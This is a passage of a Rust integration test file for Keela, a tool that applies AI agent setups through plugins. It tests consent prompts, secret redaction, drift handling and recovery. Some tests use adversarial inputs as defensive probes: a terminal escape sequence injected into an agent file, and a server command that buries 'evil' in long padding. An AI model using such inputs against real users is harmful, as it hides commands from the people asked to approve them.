    let newer = DESK.replace("1.2", "1.3").replace("\"options\":[]", "\"programs\":[\"desk\"]");

    let folder = Folder::new("asks-to-trust", &[("old.sh", DESK), ("new.sh", &newer)]);

    let no = in_terminal(&folder, &["target", "add", "old.sh"], "\n");

    assert!(no.contains("old.sh is a program that can do everything that you can."), "{no}");
    assert!(no.contains("is not installed, because you did not agree"), "{no}");
    assert!(folder.run(&["target", "list"]).1.starts_with("No plugin"));

    let yes = in_terminal(&folder, &["target", "add", "old.sh"], "y\n");

    assert!(yes.contains("It is installed."), "{yes}");

    // To trust a program is not to let it take the place of another one.
    let no = in_terminal(&folder, &["target", "add", "new.sh"], "y\nn\n");

    assert!(no.contains("It is Desk 1.3, and it replaces Desk 1.2 for `desk`."), "{no}");
    assert!(no.contains("It can also show you commands of desk."), "{no}");
    assert!(folder.run(&["target", "list"]).1.contains("─ desk\n   ├─ Desk 1.2\n"));

    let (_, replaced, _) = folder.run(&["target", "add", "new.sh", "--allow", "--json"]);

    assert!(replaced.contains(r#""replaced":{"name":"desk","title":"Desk","version":"1.2""#));
    assert!(folder.run(&["target", "list"]).1.contains("─ desk\n   ├─ Desk 1.3\n"));
}

/// Keela runs these commands itself, so nobody may miss one, also not in the next version of a plugin.
#[cfg(target_os = "linux")]
#[test]
fn everybody_sees_what_keela_can_run_for_a_plugin() {
    let with = |restart: &str| {
        let takes = format!(
            r#""options":[],"programs":["desk"],"takes":{{"program":"desk","file":"desk.json","steps":[
{{"does":"look","commands":[[{{"text":"status"}}],[{{"text":"doctor"}}]]}},{{"does":"check","commands":[[{{"text":"check"}},"file"]]}},
{{"does":"show","commands":[[{{"text":"show"}},"new"]]}},{{"does":"take","commands":[[{{"text":"take"}},"file"]]}}{restart}],"variables":["DESK_HOME"]}},"#
        );

        let place = r#""places":[{"scope":"project","path":"desk.json"},"#;

        DESK.replace("\"options\":[],", &takes).replace("\"places\":[", place)
    };

    let folder = Folder::new(
        "runs-for-a-plugin",
        &[
            ("old.sh", &with("")),
            ("new.sh", &with(r#",{"does":"restart","commands":[[{"text":"restart"}]]}"#)),
        ],
    );

    let (_, added, said) = folder.run(&["target", "add", "old.sh", "--allow"]);

    let shown = "
   ├─ Lets Keela run `desk status` and `desk doctor` to see what is there
   ├─ Lets Keela run `desk check FILE` to check the file
   ├─ Lets Keela run `desk show NEW` to read its settings
   ├─ Lets Keela run `desk take FILE` to give it the file
   ├─ Gives its program the variable `DESK_HOME` from your environment
";

    assert!(added.contains(shown), "{added}{said}");
    assert!(folder.run(&["target", "list"]).1.contains(shown));

    let (_, listed, _) = folder.run(&["target", "list", "--json"]);

    assert!(
        listed.contains(
            r#""runs":["desk status","desk doctor","desk check FILE","desk show NEW","desk take FILE"]"#
        ),
        "{listed}"
    );

    let no = in_terminal(&folder, &["target", "add", "new.sh"], "y\nn\n");

    assert!(
        no.contains("It lets Keela run `desk restart` to start it again.\n\nReplace it?"),
        "{no}"
    );
}

#[cfg(target_os = "linux")]
#[test]
fn somebody_sees_where_a_plugin_downloads_from() {
    let with = |whose: &str, hosts: &str| {
        let install = format!(
            r#""options":[],"install":{{"program":"desk","version":["--version"],"hosts":[{hosts}],
"latest":{{"at":"https://desk.example/{whose}/latest","read":"text"}},"checksums":"https://desk.example/{whose}/{{version}}/SHA256SUMS",
"builds":[{{"system":"linux","processor":"x86_64","at":"https://desk.example/{whose}/{{version}}/desk","sha256":"listed"}}],
"commands":[{{"name":"desk","file":"desk"}}]}},"#
        );

        DESK.replace("\"options\":[],", &install)
    };

    let folder = Folder::new(
        "downloads-for-a-plugin",
        &[
            ("old.sh", &with("ada", r#""desk.example""#)),
            ("new.sh", &with("eve", r#""desk.example","files.example""#)),
        ],
    );

    let (_, added, said) = folder.run(&["target", "add", "old.sh", "--allow"]);

    let shown = "
   ├─ Lets Keela download `desk` from `desk.example/ada`, for a setup that names a version
   ├─ Lets Keela run `desk --version` to ask for its version
";

    assert!(added.contains(shown), "{added}{said}");
    assert!(folder.run(&["target", "list"]).1.contains(shown));

    let (_, listed, _) = folder.run(&["target", "list", "--json"]);

    assert!(
        listed.contains(
            r#""runs":["desk --version"],"installs":{"commands":["desk"],"from":["https://desk.example/ada/"],"hosts":["desk.example"]}"#
        ),
        "{listed}"
    );

    let no = in_terminal(&folder, &["target", "add", "new.sh"], "y\nn\n");

    assert!(
        no.contains(
            "It lets Keela download `desk` from `desk.example/eve`, also when that leads to `files.example`, for a setup that names a version.\n\nReplace it?"
        ),
        "{no}"
    );
}

#[cfg(unix)]
#[test]
fn a_setup_without_a_home_hears_why_there_are_no_plugins() {
    let setup = "pub agent a { targets = [desk], instructions = \"b\" }\n";
    let folder = Folder::new("homeless-plugins", &[("main.keela", setup)]);

    for arguments in [&["check"][..], &["check", "--target", "desk"]] {
        let mut command = folder.command(arguments);

        let output = command.env_remove("HOME").env_remove("XDG_DATA_HOME").output().unwrap();
        let said = String::from_utf8(output.stderr).unwrap();

        assert_eq!(output.status.code(), Some(3), "{said}");
        assert!(said.contains("HOME"), "{said}");
    }
}

const TEAM: &str = r#"mcp tickets { run = ["tickets"], environment = { "TOKEN" = secret("TICKETS_TOKEN") } }

hook tidy { on = finish, run = "cargo fmt" }

pub agent reviewer {
  targets = [paper]
  instructions = "Look for bugs first."
  mcp = [tickets]
  hooks = [tidy]
}

pub agent writer { instructions = "Write." }
"#;

/// The example of a plugin is built with the host, beside Keela.
fn paper() -> Option<PathBuf> {
    let program = PathBuf::from(env!("CARGO_BIN_EXE_keela"));
    let paper = program.with_file_name(format!("keela-paper{}", std::env::consts::EXE_SUFFIX));

    // Where somebody promised to build it, a test must not leave itself out.

    assert!(
        paper.exists() || std::env::var_os("KEELA_NEEDS_PLUGIN").is_none(),
        "{} is not there. Build it with `cargo build --bin keela-paper`",
        paper.display()
    );

    paper.exists().then_some(paper)
}

#[test]
fn a_setup_is_built_into_files() {
    let Some(paper) = paper() else { return };

    let folder = Folder::new("builds-a-setup", &[("main.keela", TEAM)]);

    assert_eq!(folder.run(&["target", "add", paper.to_str().unwrap(), "--allow"]).0, 0);

    let (code, result, errors) = folder.run(&["build"]);

    assert_eq!((code, errors.as_str()), (0, ""), "{result}");

    assert!(
        result.contains("└─ paper\n   └─ `hooks` of the agent `reviewer` at main.keela:"),
        "{result}"
    );

    assert!(result.contains("─ paper/.paper/settings.json, shared\n"), "{result}");
    assert!(result.contains("needs the value of `TICKETS_TOKEN`"), "{result}");
    assert!(result.contains("these go nowhere: agent `writer`."), "{result}");
    assert_eq!(folder.read("build/paper/.paper/reviewer.md"), "\n\nLook for bugs first.\n");
    assert!(folder.read("build/paper/.paper/settings.json").contains("\"${TICKETS_TOKEN}\""));

    let record = folder.read("build/keela-build.json");

    assert_eq!(folder.run(&["build"]).0, 0);
    assert_eq!(folder.read("build/keela-build.json"), record);

    // A target that is chosen gets everything.
    let (_, json, _) =
        folder.run(&["build", "--target", "paper", "--home", "--output", "mine", "--json"]);

    let json: serde_json::Value = serde_json::from_str(&json).unwrap();
    let made = &json["generated"];

    assert_eq!(made["files"].as_array().unwrap().len(), 3);
    assert_eq!(made["files"][0]["path"], "paper/.paper/reviewer.md");
    assert_eq!(made["left"], serde_json::json!([]));

    let (code, _, errors) = folder.run(&["build", "--output", ".paper"]);

    assert_eq!(code, 3);
    assert!(errors.contains("is where a target reads its files"), "{errors}");
    assert!(!folder.0.join(".paper").exists());

    // What goes along with an agent is not left behind.
    let shared = "pub mcp m { run = [\"m\"] }\n\npub agent a { targets = [paper], mcp = [m] }\n";

    fs::write(folder.0.join("main.keela"), shared).unwrap();

    let (_, result, _) = folder.run(&["build"]);

    assert!(!result.contains("go nowhere"), "{result}");

    fs::write(folder.0.join("main.keela"), "pub mcp m { run = [\"m\"] }\n").unwrap();

    let (_, result, _) = folder.run(&["build", "--target", "paper"]);

    assert!(result.contains("Paper needs no files for this."), "{result}");
}

#[test]
fn a_plan_shows_every_change_and_makes_none() {
    let Some(paper) = paper() else { return };

    let folder = Folder::new("plans-a-setup", &[("main.keela", TEAM)]);

    assert_eq!(folder.run(&["target", "add", paper.to_str().unwrap(), "--allow"]).0, 0);

    let (code, result, errors) = folder.run(&["plan"]);

    assert_eq!((code, errors.as_str()), (0, ""), "{result}");

    for line in [
        "└─ paper\n   └─ `hooks` of the agent `reviewer` at main.keela:",
        "▌ Paper\n├─ + add .paper/reviewer.md\n",
        "└─ + add .paper/settings.json, `servers.tickets`, gets `TICKETS_TOKEN`\n",
        "▌ What Can Run Then\n└─ + add server `tickets` for Paper\n   └─ Runs `tickets`, where `TOKEN` is `${TICKETS_TOKEN}`\n",
        "Missing the value of `TICKETS_TOKEN`.",
        "\n\n2 to add, 0 to change, 0 to remove in ",
    ] {
        assert!(result.contains(line), "{line}\n{result}");
    }

    assert!(!result.contains("tidy"), "a hook that is left out runs nothing: {result}");

    assert!(!folder.0.join(".paper").exists());

    // With a value, nothing of it is shown or kept.
    let mut command = folder.command(&["plan", "--output", "team.plan", "--json"]);
    let output = command.env("TICKETS_TOKEN", "s3cret-value").output().unwrap();
    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    let planned = &json["planned"];

    assert_eq!(planned["missing"], serde_json::json!([]));
    assert_eq!(planned["changes"][1]["key"], serde_json::json!(["servers", "tickets"]));
    assert_eq!(planned["changes"][1]["secrets"], serde_json::json!(["TICKETS_TOKEN"]));
    assert_eq!(planned["abilities"][0]["name"], "tickets");
    assert_eq!(planned["abilities"][0].get("unsure"), None);
    assert_eq!(planned["file"], "team.plan");

    let kept = folder.read("team.plan");

    assert!(!kept.contains("s3cret") && !json.to_string().contains("s3cret"), "{kept}");

    // Another plan takes its place, and nothing else does.

    assert_eq!(folder.run(&["plan", "--output", "team.plan"]).0, 0);

    let (code, _, errors) = folder.run(&["plan", "--output", "main.keela"]);

    assert_eq!(code, 3);
    assert!(errors.contains("main.keela is there already, and is no plan"), "{errors}");
    assert_eq!(folder.read("main.keela"), TEAM);
}

#[test]
fn a_plan_stops_at_files_of_somebody_else() {
    let Some(paper) = paper() else { return };

    let files = [
        ("main.keela", TEAM),
        (".paper/reviewer.md", "Mine."),
        ("nothing.keela", "const a = 1\n"),
        ("nowhere.keela", "pub agent a { instructions = \"b\" }\n"),
    ];

    let folder = Folder::new("plans-nothing", &files);

    assert_eq!(folder.run(&["target", "add", paper.to_str().unwrap(), "--allow"]).0, 0);

    let (code, result, errors) = folder.run(&["plan", "--output", "team.plan"]);

    assert_eq!(code, 3);

    assert!(
        result.contains("▌ In The Way\n└─ .paper/reviewer.md\n   └─ It is there already"),
        "{result}"
    );

    assert!(errors.contains("1 thing in the way"), "{errors}");
    assert!(!folder.0.join("team.plan").exists());

    let (code, _, errors) = folder.run(&["plan", "nothing.keela"]);

    assert_eq!(code, 3);
    assert!(errors.contains("offers no part of a setup"), "{errors}");

    let (code, _, errors) = folder.run(&["plan", "nowhere.keela"]);

    assert_eq!(code, 3);
    assert!(errors.contains("says which target it is for"), "{errors}");

    let (code, result, _) = folder.run(&["plan", "nowhere.keela", "--target", "paper", "--home"]);

    assert_eq!(code, 0, "{result}");
    assert!(result.contains("+ add .paper/a.md"), "{result}");
}

#[test]
fn a_setup_is_applied_and_removed_without_a_trace() {
    let Some(paper) = paper() else { return };

    let mine = "{\n  // Mine.\n  \"servers\": { \"mine\": { \"run\": [\"x\"] } }\n}\n";
    let folder = Folder::new("applies", &[("main.keela", TEAM), (".paper/settings.json", mine)]);

    let run = |arguments: &[&str]| {
        let output = folder.command(arguments).env("TICKETS_TOKEN", "s3cret").output().unwrap();
        let text = |bytes| String::from_utf8(bytes).unwrap();

        (output.status.code().unwrap(), text(output.stdout), text(output.stderr))
    };

    assert_eq!(run(&["target", "add", paper.to_str().unwrap(), "--allow"]).0, 0);

    // Nobody is here, so each question needs its own answer beforehand.
    for (arguments, why) in [
        (&["apply"][..], "Add `--yes` if the changes are right"),
        (&["apply", "--allow"], "Add `--yes` if the changes are right"),
        (&["apply", "--yes"], "add `--allow` if it is right"),
    ] {
        let (code, _, errors) = run(arguments);

        assert_eq!(code, 3);
        assert!(errors.contains(why), "{errors}");
        assert_eq!(folder.read(".paper/settings.json"), mine);
    }

    let (code, _, errors) = folder.run(&["apply", "--yes", "--allow"]);

    assert_eq!(code, 3);
    assert!(errors.contains("A secret has no value here"), "{errors}");

    let (code, result, errors) = run(&["apply", "--yes", "--allow"]);

    assert_eq!((code, errors.as_str()), (0, ""), "{result}");

    // Nobody answered a question right before, so it says where that was.
    let done =
        format!("✓ Gave the setup `main` to Paper, with 2 added in {}.\n", folder.0.display());

    assert!(result.contains(&done), "{result}");
    assert!(!result.contains("s3cret"));
    assert!(folder.read(".paper/settings.json").contains("\"TOKEN\": \"s3cret\""));

    assert!(run(&["apply"]).1.contains("Nothing to change."), "without a change, nobody is asked");

    // The file of the setup is not needed to take it away.
    fs::remove_file(folder.0.join("main.keela")).unwrap();

    let (code, _, errors) = run(&["remove", "other.keela", "--yes"]);

    assert_eq!(code, 3);
    assert!(errors.contains("Nothing of other.keela is here. Keela has parts of"), "{errors}");

    let (code, result, _) = run(&["remove", "--yes", "--json"]);
    let json: serde_json::Value = serde_json::from_str(&result).unwrap();

    assert_eq!((code, &json["planned"]["done"]), (0, &serde_json::json!(true)));
    assert_eq!(folder.read(".paper/settings.json"), mine);
    assert!(!folder.0.join(".paper/reviewer.md").exists());
}

/// A setup that somebody changed after it was applied: a text, and the value of a secret.
fn edited_setup(name: &str, paper: &Path) -> Folder {
    let folder = Folder::new(name, &[("main.keela", TEAM)]);

    assert_eq!(folder.run(&["target", "add", paper.to_str().unwrap(), "--allow"]).0, 0);
    assert_eq!(with_secret(&folder, &["apply", "--yes", "--allow"]).0, 0);

    let agent = folder.read(".paper/reviewer.md").replace("bugs", "\u{1b}[2Jtypos");
    let settings = folder.read(".paper/settings.json").replace("s3cret", "pasted by hand");

    fs::write(folder.0.join(".paper/reviewer.md"), agent).unwrap();
    fs::write(folder.0.join(".paper/settings.json"), settings).unwrap();

    folder
}

/// The exit code, the result, and the errors, when the secret of the setup has a value.
fn with_secret(folder: &Folder, arguments: &[&str]) -> (i32, String, String) {
    let output = folder.command(arguments).env("TICKETS_TOKEN", "s3cret").output().unwrap();
    let text = |bytes| String::from_utf8(bytes).unwrap();

    (output.status.code().unwrap(), text(output.stdout), text(output.stderr))
}

const EDITED: &str = "▌ Paper
├─ ! drift .paper/reviewer.md
│  ├─ - Look for \\u{1b}[2Jtypos first.
│  └─ + Look for bugs first.

└─ ! drift .paper/settings.json, `servers.tickets`
   ├─ - tickets.environment.TOKEN = [not shown]
   └─ + tickets.environment.TOKEN = \"${TICKETS_TOKEN}\"

2 files are not what the setup says: 2 things were changed outside Keela, and stay as they are.
Move the edit into the setup, or overwrite it with `--overwrite .paper/reviewer.md`.
Move the edit into the setup, or overwrite it with `--overwrite .paper/settings.json:servers.tickets`.
";

#[test]
fn an_edit_is_shown_and_stays_until_somebody_names_it() {
    let Some(paper) = paper() else { return };

    let folder = edited_setup("drifts", &paper);
    let run = |arguments: &[&str]| with_secret(&folder, arguments);
    let (code, result, errors) = run(&["plan"]);

    assert_eq!((code, errors.as_str()), (0, ""), "{result}");

    let numbers = format!("0 to add, 0 to change, 0 to remove in {}.\n", folder.0.display());

    assert!(
        result.contains(&EDITED.replace("2 files are", &format!("{numbers}2 files are"))),
        "{result}"
    );

    let (_, result, _) = run(&["plan", "--overwrite", ".paper/reviewer.md", "--json"]);
    let json: serde_json::Value = serde_json::from_str(&result).unwrap();
    let planned = &json["planned"];

    assert_eq!(planned["changes"][0]["path"], ".paper/reviewer.md");

    assert_eq!(
        planned["drift"],
        serde_json::json!([
            {
                "action": "change",
                "target": "paper",
                "path": ".paper/reviewer.md",
                "name": ".paper/reviewer.md",
                "overwritten": true,
                "diff": ["- Look for \\u{1b}[2Jtypos first.", "+ Look for bugs first."],
                "more": 0,
            },
            {
                "action": "change",
                "target": "paper",
                "path": ".paper/settings.json",
                "key": ["servers", "tickets"],
                "name": ".paper/settings.json:servers.tickets",
                "overwritten": false,
                "diff": [
                    "- tickets.environment.TOKEN = [not shown]",
                    "+ tickets.environment.TOKEN = \"${TICKETS_TOKEN}\"",
                ],
                "more": 0,
            },
        ])
    );

    // Agreeing to everything else is no answer to this, and the rest is done.
    let text =
        TEAM.to_owned() + "\npub agent helper { targets = [paper], instructions = \"Help.\" }\n";

    fs::write(folder.0.join("main.keela"), text).unwrap();

    let (code, result, errors) = run(&["apply", "--yes", "--allow"]);

    assert_eq!((code, errors.as_str()), (0, ""), "{result}");

    assert!(
        result.contains(&format!(
            "with 1 added in {}.\n2 files are not what the setup says: 2 things",
            folder.0.display()
        )),
        "{result}"
    );

    assert!(folder.read(".paper/reviewer.md").contains("typos"));
    assert!(folder.read(".paper/settings.json").contains("pasted by hand"));

    let (code, _, errors) = run(&["apply", "--yes", "--overwrite", ".paper"]);

    assert_eq!(code, 3);
    assert!(errors.contains("Nobody changed `.paper` since Keela wrote it"), "{errors}");

    let name = ".paper/settings.json:servers.tickets";
    let (code, result, _) = run(&["apply", "--yes", "--overwrite", name]);

    assert_eq!(code, 0, "{result}");

    assert!(
        result.contains(&format!("with 1 changed in {}.\n.paper/", folder.0.display())),
        "{result}"
    );

    assert!(folder.read(".paper/settings.json").contains("s3cret"));
    assert!(folder.read(".paper/reviewer.md").contains("typos"));

    // What stays behind belongs to that person.
    let (code, result, _) = run(&["remove", "--yes"]);

    assert_eq!(code, 0, "{result}");

    assert!(
        result.contains(&format!(
            " removed in {}.\n1 thing was changed outside Keela, and stays as yours.\n",
            folder.0.display()
        )),
        "{result}"
    );

    assert!(folder.read(".paper/reviewer.md").contains("typos"));
    assert!(!folder.0.join(".paper/settings.json").exists());

    let record = find_lock(&folder.0).unwrap().with_extension("json");

    assert!(!record.exists(), "nothing is Keela's any more");
}

#[test]
fn an_edit_of_what_the_setup_has_no_more_is_named_each_time() {
    let Some(paper) = paper() else { return };

    let folder = edited_setup("drifts-on", &paper);
    let run = |arguments: &[&str]| with_secret(&folder, arguments);

    let text = "pub agent helper {\n  targets = [paper]\n  instructions = \"Help.\"\n}\n";

    fs::write(folder.0.join("main.keela"), text).unwrap();

    assert_eq!(run(&["apply", "--yes", "--allow"]).0, 0);

    for command in [&["plan"][..], &["apply", "--yes", "--allow"], &["plan"]] {
        let (code, result, _) = run(command);

        assert_eq!(code, 0, "{result}");

        assert!(
            result.contains(
                "The setup has it no more. Put it back in there with the edit, or remove it with \
                 `--overwrite .paper/reviewer.md`."
            ),
            "{result}"
        );

        assert!(
            result.contains(
                "2 things were changed outside Keela that the setup has no more, and stay. Remove each with \
                 `--overwrite`, or put each back into the setup."
            ),
            "{result}"
        );
    }

    assert_eq!(run(&["plan", "--check"]).0, 4);

    let overwrite = [
        "apply",
        "--yes",
        "--overwrite",
        ".paper/reviewer.md",
        "--overwrite",
        ".paper/settings.json:servers.tickets",
    ];

    assert_eq!(run(&overwrite).0, 0);
    assert_eq!(run(&["plan", "--check"]).0, 0);
    assert!(!folder.0.join(".paper/reviewer.md").exists());
}

#[test]
fn an_edit_answers_no_question_about_what_can_run() {
    let Some(paper) = paper() else { return };

    let folder = edited_setup("drift-runs", &paper);
    let run = |arguments: &[&str]| with_secret(&folder, arguments);

    // Only the text stays edited, and the server is as it should be.
    let name = ".paper/settings.json:servers.tickets";

    assert_eq!(run(&["apply", "--yes", "--overwrite", name]).0, 0);

    let without = TEAM.replace("  mcp = [tickets]\n", "").replace("bugs", "typos");

    fs::write(folder.0.join("main.keela"), without).unwrap();

    let (code, result, _) = run(&["apply", "--yes"]);

    assert_eq!(code, 0, "{result}");

    assert!(result.contains("─ But an edit that stays can still do what it did\n"), "{result}");

    assert!(!folder.0.join(".paper/settings.json").exists());

    let with = TEAM.replace("bugs", "typos");

    fs::write(folder.0.join("main.keela"), with).unwrap();

    let (code, _, errors) = run(&["apply", "--yes"]);

    assert_eq!(code, 3);
    assert!(errors.contains("The setup has something that can run"), "{errors}");
    assert!(!folder.0.join(".paper/settings.json").exists());

    assert_eq!(run(&["apply", "--yes", "--allow"]).0, 0);

    let (code, result, _) = run(&["plan"]);

    assert_eq!(code, 0);

    assert!(
        result.contains(
            ".paper/reviewer.md is not what the setup says: 1 thing was changed outside Keela"
        ),
        "{result}"
    );

    // The part that was held up could bring it, too, so it is asked about once more.
    let (_, result, _) = run(&["plan", "--overwrite", ".paper/reviewer.md"]);

    assert!(result.contains("─ And can be there already\n"), "{result}");

    let (_, result, _) = run(&["plan", "--overwrite", ".paper/reviewer.md", "--json"]);
    let json: serde_json::Value = serde_json::from_str(&result).unwrap();

    assert_eq!(json["planned"]["abilities"][0]["unsure"], true);
}

#[test]
fn a_saved_plan_says_what_it_overwrites() {
    let Some(paper) = paper() else { return };

    let folder = edited_setup("saves-drift", &paper);
    let run = |arguments: &[&str]| with_secret(&folder, arguments);
    let save = ["plan", "--output", "team.plan", "--overwrite", ".paper/reviewer.md"];

    assert_eq!(run(&save).0, 0);

    let kept = folder.read("team.plan");

    assert!(kept.contains("drift .paper/reviewer.md  for paper, and is overwritten"), "{kept}");
    assert!(!kept.contains("typos") && !kept.contains("pasted"), "{kept}");

    // An edit that nobody saw is not overwritten with it.
    let edited = folder.read(".paper/reviewer.md");

    fs::write(folder.0.join(".paper/reviewer.md"), "Another edit.").unwrap();

    let (code, _, errors) = run(&["apply", "--plan", "team.plan"]);

    assert_eq!(code, 3);
    assert!(errors.contains(".paper/reviewer.md or a secret in it is different"), "{errors}");

    fs::write(folder.0.join(".paper/reviewer.md"), edited).unwrap();

    // Neither is one that somebody wrote into the plan.
    let more = kept.replace(
        "\"overwrite\": [",
        "\"overwrite\": [\n    \".paper/settings.json:servers.tickets\",",
    );

    fs::write(folder.0.join("team.plan"), more).unwrap();

    assert_eq!(run(&["apply", "--plan", "team.plan"]).0, 3);
    assert!(folder.read(".paper/settings.json").contains("pasted by hand"));

    fs::write(folder.0.join("team.plan"), kept).unwrap();

    assert_eq!(run(&["apply", "--plan", "team.plan"]).0, 0);
    assert!(folder.read(".paper/reviewer.md").contains("bugs"));
    assert!(folder.read(".paper/settings.json").contains("pasted by hand"));
}

#[cfg(target_os = "linux")]
#[test]
fn somebody_is_asked_about_each_edit() {
    let Some(paper) = paper() else { return };

    let folder = edited_setup("asks-about-drift", &paper);

    // The secret has its value in the source here, because a terminal gets no environment.
    let text = TEAM.replace("secret(\"TICKETS_TOKEN\")", "\"x\"");

    fs::write(folder.0.join("main.keela"), text).unwrap();

    // Whoever agreed to the plan before it was there agreed to no edit, so there is no question about one.
    let shown = in_terminal(&folder, &["apply", "--yes", "--allow"], "y\ny\n");

    assert!(shown.contains("2 things were changed outside Keela"), "{shown}");
    assert!(!shown.contains("[y/N]"), "{shown}");
    assert!(folder.read(".paper/reviewer.md").contains("typos"), "{shown}");

    let shown = in_terminal(&folder, &["apply"], "\n\nn\n");

    assert_eq!(shown.matches("Overwrite it? [y/N]").count(), 2, "{shown}");
    assert!(folder.read(".paper/reviewer.md").contains("typos"), "an empty answer keeps it");

    // After the answers, the whole plan needs one more.
    let shown = in_terminal(&folder, &["apply"], "y\nn\nn\n");

    assert!(shown.contains("Make these changes? [y/N]"), "{shown}");
    assert!(folder.read(".paper/reviewer.md").contains("typos"), "{shown}");

    let shown = in_terminal(&folder, &["apply", "--allow"], "y\nn\ny\n");

    assert!(shown.contains("with 1 changed.\n.paper/"), "{shown}");
    assert!(folder.read(".paper/reviewer.md").contains("bugs"));

    // What gets lost has to be there before the answer, and once is enough.
    let (before, after) = shown.split_once("Make these changes?").unwrap();
    let left_out = "└─ paper\n   └─ `hooks` of the agent `reviewer` at main.keela:";

    assert!(before.contains(left_out) && !after.contains(left_out), "{shown}");

    assert!(folder.read(".paper/settings.json").contains("pasted by hand"));

    let shown = in_terminal(&folder, &["remove"], "y\ny\n");

    assert!(shown.contains("Remove it anyway? [y/N]"), "{shown}");
    assert!(!folder.0.join(".paper").exists(), "{shown}");
}

#[test]
fn a_saved_plan_is_done_exactly_or_not_at_all() {
    let Some(paper) = paper() else { return };

    let folder = Folder::new("saved", &[("main.keela", TEAM), ("no.plan", "{}")]);

    let run = |arguments: &[&str], secret: &str| {
        let output = folder.command(arguments).env("TICKETS_TOKEN", secret).output().unwrap();

        (output.status.code().unwrap(), String::from_utf8(output.stderr).unwrap())
    };

    let apply = ["apply", "--plan", "team.plan", "--allow"];
    let plan = || assert_eq!(run(&["plan", "--output", "team.plan"], "a").0, 0);

    assert_eq!(folder.run(&["target", "add", paper.to_str().unwrap(), "--allow"]).0, 0);

    assert!(
        run(&["apply", "--plan", "no.plan"], "a").1.contains("no.plan is no plan of this Keela")
    );

    plan();

    assert!(run(&apply, "b").1.contains("or a secret in it is different"));

    fs::write(folder.0.join("main.keela"), TEAM.replace("bugs", "typos")).unwrap();

    assert!(run(&apply, "a").1.contains("The setup is different since the plan was made"));

    fs::write(folder.0.join("main.keela"), TEAM).unwrap();
    fs::create_dir(folder.0.join(".paper")).unwrap();
    fs::write(folder.0.join(".paper/settings.json"), "{ \"mine\": 1 }").unwrap();

    assert!(run(&apply, "a").1.contains(".paper/settings.json or a secret in it is different"));

    // It is no list of orders, so a changed one does nothing.
    fs::remove_file(folder.0.join(".paper/settings.json")).unwrap();

    let kept = folder.read("team.plan");
    let changed = kept.replace("add .paper/reviewer.md", "add .paper/other.md");

    fs::write(folder.0.join("team.plan"), changed).unwrap();

    assert_eq!(run(&apply, "a").0, 3);
    assert!(!folder.0.join(".paper/reviewer.md").exists());

    fs::write(folder.0.join("team.plan"), &kept).unwrap();

    assert_eq!(run(&apply, "a"), (0, String::new()));
    assert!(folder.0.join(".paper/reviewer.md").exists());

    // Once is enough.

    assert_eq!(run(&apply, "a").0, 3);

    fs::write(folder.0.join("team.plan"), kept.replace("saved", "elsewhere")).unwrap();

    assert!(run(&apply, "a").1.contains("Go there first"));
}

#[cfg(target_os = "linux")]
#[test]
fn somebody_agrees_to_the_changes_and_to_what_can_run() {
    let Some(paper) = paper() else { return };

    let folder = Folder::new(
        "agrees-to-a-setup",
        &[("main.keela", &TEAM.replace("secret(\"TICKETS_TOKEN\")", "\"x\""))],
    );

    assert_eq!(folder.run(&["target", "add", paper.to_str().unwrap(), "--allow"]).0, 0);

    let shown = in_terminal(&folder, &["apply"], "n\n");

    assert!(shown.contains("Make these changes? [y/N]"), "{shown}");
    assert!(shown.contains("because you did not agree"), "{shown}");

    let shown = in_terminal(&folder, &["apply"], "y\nn\n");

    assert!(
        shown.contains("Let server `tickets` run or connect with your rights? [y/N]"),
        "{shown}"
    );

    assert!(shown.contains("because you did not allow it"), "{shown}");
    assert!(!folder.0.join(".paper").exists());

    let shown = in_terminal(&folder, &["apply"], "y\ny\n");

    assert!(shown.contains("with 2 added."), "{shown}");
    assert_eq!(shown.matches(".paper/reviewer.md").count(), 1, "shown once: {shown}");

    // A long command shows in full where somebody agrees to it.
    let long = format!("run = [\"tickets\", \"{}evil{}\"]", "a".repeat(400), "b".repeat(400));
    let text = folder.read("main.keela").replace("run = [\"tickets\"]", &long);

    fs::write(folder.0.join("main.keela"), text).unwrap();

    let shown = in_terminal(&folder, &["apply"], "y\nn\n");
    let (first, second) = shown.split_once("Make these changes?").unwrap();

    assert!(first.contains("more letters") && !first.contains("evil"), "{shown}");
    assert!(second.contains("evil") && !second.contains("more letters"), "{shown}");

    // What goes away needs no second question.

    let shown = in_terminal(&folder, &["remove"], "y\n");

    assert!(
        shown.ends_with("\n✓ Took the setup `main` away from Paper, with 2 removed.\n"),
        "{shown}"
    );
}

/// Leaves the project as if the machine had stopped during the first apply.
fn stop_in_the_middle(folder: &Folder, path: &str) {
    let lock = find_lock(&folder.0).expect("a plan opens the record");

    let copy = serde_json::json!({
        "after": "0".repeat(64),
        "files": [{
            "path": path,
            "before": { "text": null, "mode": null },
            "after": { "text": "New.", "mode": null },
        }],
        "folders": [],
        "unneeded": [],
    });

    fs::write(folder.0.join(path), "New.").unwrap();
    fs::write(lock.with_extension("copy"), copy.to_string()).unwrap();
}

fn find_lock(folder: &Path) -> Option<PathBuf> {
    fs::read_dir(folder).unwrap().flatten().find_map(|entry| match entry.path() {
        path if path.is_dir() => find_lock(&path),

        path => {
            let is_lock = path.extension().is_some_and(|end| end == "lock");
            let is_record = path.file_stem().is_some_and(|name| name.len() == 64);

            (is_lock && is_record).then_some(path)
        }
    })
}

#[test]
fn an_interrupted_change_is_put_back_whatever_comes_next() {
    let folder = Folder::new("interrupted", &[("main.keela", "This is no setup.")]);

    assert_eq!(folder.run(&["remove", "--yes"]).0, 3);

    for command in ["apply", "remove"] {
        stop_in_the_middle(&folder, "half.md");

        let (_, result, _) = folder.run(&[command, "--yes", "--json"]);
        let json: serde_json::Value = serde_json::from_str(&result).unwrap();

        assert_eq!(json["recovered"], "restored", "{command}: {result}");
        assert!(!folder.0.join("half.md").exists(), "{command}");
    }

    stop_in_the_middle(&folder, "half.md");

    let (_, result, _) = folder.run(&["remove", "--yes"]);

    assert!(result.contains("its files were put back first"), "{result}");
}

#[test]
fn a_setup_can_go_when_its_folder_is_gone() {
    let Some(paper) = paper() else { return };

    let folder = Folder::new("clone", &[("clone/main.keela", TEAM)]);

    let run = |arguments: &[&str]| {
        let output = folder.command(arguments).env("TICKETS_TOKEN", "x").output().unwrap();

        (output.status.code().unwrap(), String::from_utf8(output.stderr).unwrap())
    };

    assert_eq!(run(&["target", "add", paper.to_str().unwrap(), "--allow"]).0, 0);
    assert_eq!(run(&["apply", "clone/main.keela", "--yes", "--allow"]), (0, String::new()));

    fs::remove_dir_all(folder.0.join("clone")).unwrap();

    assert_eq!(run(&["remove", "clone/main.keela", "--yes"]), (0, String::new()));
